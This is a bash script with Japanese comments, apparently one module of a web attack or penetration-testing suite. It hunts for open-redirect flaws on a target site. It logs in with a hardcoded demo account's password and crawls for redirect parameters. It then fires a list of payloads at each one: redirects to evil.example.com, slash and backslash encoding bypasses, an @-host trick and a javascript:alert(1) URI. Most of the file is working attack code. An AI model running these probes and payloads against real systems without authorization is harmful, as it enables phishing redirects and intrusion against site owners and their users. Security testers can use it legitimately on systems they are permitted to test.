#!/bin/bash
# オープンリダイレクト
# クロールで発見したリダイレクト系パラメータを持つエンドポイントを対象に試行

source "$(dirname "$0")/common.sh"

log "=== オープンリダイレクト ==="

# Step1: 認証なしでリダイレクト系パラメータを持つURLを探す
log "Step1: リダイレクト系パラメータを持つエンドポイントを探索..."
REDIRECT_PARAMS=("next" "redirect" "url" "return" "returnUrl" "return_url" "goto" "dest" "destination" "continue" "ref" "callback" "back" "to" "location" "forward")

REDIRECT_ENDPOINTS=()
# まず認証なしで試す（ログインページなどはnext=を持つことが多い）
for param in "${REDIRECT_PARAMS[@]}"; do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/login?${param}=/dashboard")
    if [ "$CODE" = "200" ] || [ "$CODE" = "302" ]; then
        # リダイレクト先に /dashboard が含まれるか確認
        LOCATION=$(curl -s -o /dev/null -w "%{redirect_url}" "$BASE_URL/login?${param}=/dashboard")
        if echo "$LOCATION" | grep -q "dashboard"; then
            ok "リダイレクトパラメータ発見: /login?${param}="
            REDIRECT_ENDPOINTS+=("login|$param")
        fi
    fi
    sleep 0.2
done
sleep_delay

# Step2: クロールでリダイレクト系URLを発見
log "Step2: サイトをクロールしてリダイレクト系URLを発見..."
CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL_ADDR=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)
login "$EMAIL_ADDR" "$PASS" > /dev/null

if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

# リダイレクト/go/jump 系のURLを探す
REDIR_PATHS=$(find_urls_matching "(go|redirect|jump|link|out|exit)")
for path in $REDIR_PATHS; do
    ok "リダイレクト系URL発見: $path"
    REDIRECT_ENDPOINTS+=("$path|next")
done

# クロール済みURLのhrefから?next=/?return=などを含むものを探す
while IFS= read -r path; do
    BODY=$(get "$path")
    REDIR_LINKS=$(echo "$BODY" | grep -oP 'href="\K/[^"]+\?(?:next|redirect|return|url|goto)=[^"]+' | head -3)
    for link in $REDIR_LINKS; do
        base_path=$(echo "$link" | cut -d? -f1)
        param_name=$(echo "$link" | grep -oP '\?\K[^=]+')
        ok "リダイレクトリンク発見: $link"
        REDIRECT_ENDPOINTS+=("${base_path}|${param_name}")
    done
    sleep 0.1
done < <(head -30 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# クロールで見つからなければよくあるパスを試す
if [ ${#REDIRECT_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。よくあるリダイレクトパスを試行..."
    FALLBACK_PATHS=("/go" "/redirect" "/link" "/out" "/exit" "/jump")
    for path in "${FALLBACK_PATHS[@]}"; do
        for param in "next" "url" "redirect" "to"; do
            CODE=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL${path}?${param}=/dashboard")
            if [ "$CODE" != "404" ] && [ "$CODE" != "000" ]; then
                ok "リダイレクトパス候補: ${path}?${param}= (HTTP $CODE)"
                REDIRECT_ENDPOINTS+=("${path}|${param}")
            fi
            sleep 0.2
        done
    done
fi
sleep_delay

# Step3: 発見したエンドポイントに外部URLを渡して試行
PAYLOADS=(
    "//evil.example.com"
    "https://evil.example.com"
    "http://evil.example.com"
    "//evil.example.com/%2F.."
    "\\/\\/evil.example.com"
    "/%5C/evil.example.com"
    "https://evil.example.com/fake-login"
    "@evil.example.com"
    "javascript:alert(1)"
)

for entry in $(printf '%s\n' "${REDIRECT_ENDPOINTS[@]}" | sort -u | head -5); do
    path=$(echo "$entry" | cut -d'|' -f1)
    param=$(echo "$entry" | cut -d'|' -f2)
    log "対象: ${path}?${param}=..."

    # 正常ケースを確認
    NORMAL_LOC=$(curl -s -o /dev/null -w "%{redirect_url}" "$BASE_URL${path}?${param}=/dashboard")
    ok "正常リダイレクト先: $NORMAL_LOC"

    for payload in "${PAYLOADS[@]}"; do
        LOCATION=$(curl -s -o /dev/null -w "%{redirect_url}" \
            "$BASE_URL${path}?${param}=${payload}")
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            "$BASE_URL${path}?${param}=${payload}")
        if echo "$LOCATION" | grep -qiE "evil|attacker"; then
            ok "!!! 外部リダイレクト成功: '${payload}' → $LOCATION (HTTP $CODE) !!!"
        else
            warn "リダイレクト先: '${payload}' → $LOCATION (HTTP $CODE)"
        fi
        sleep 0.3
    done
    sleep_delay
done

log "オープンリダイレクト攻撃完了"
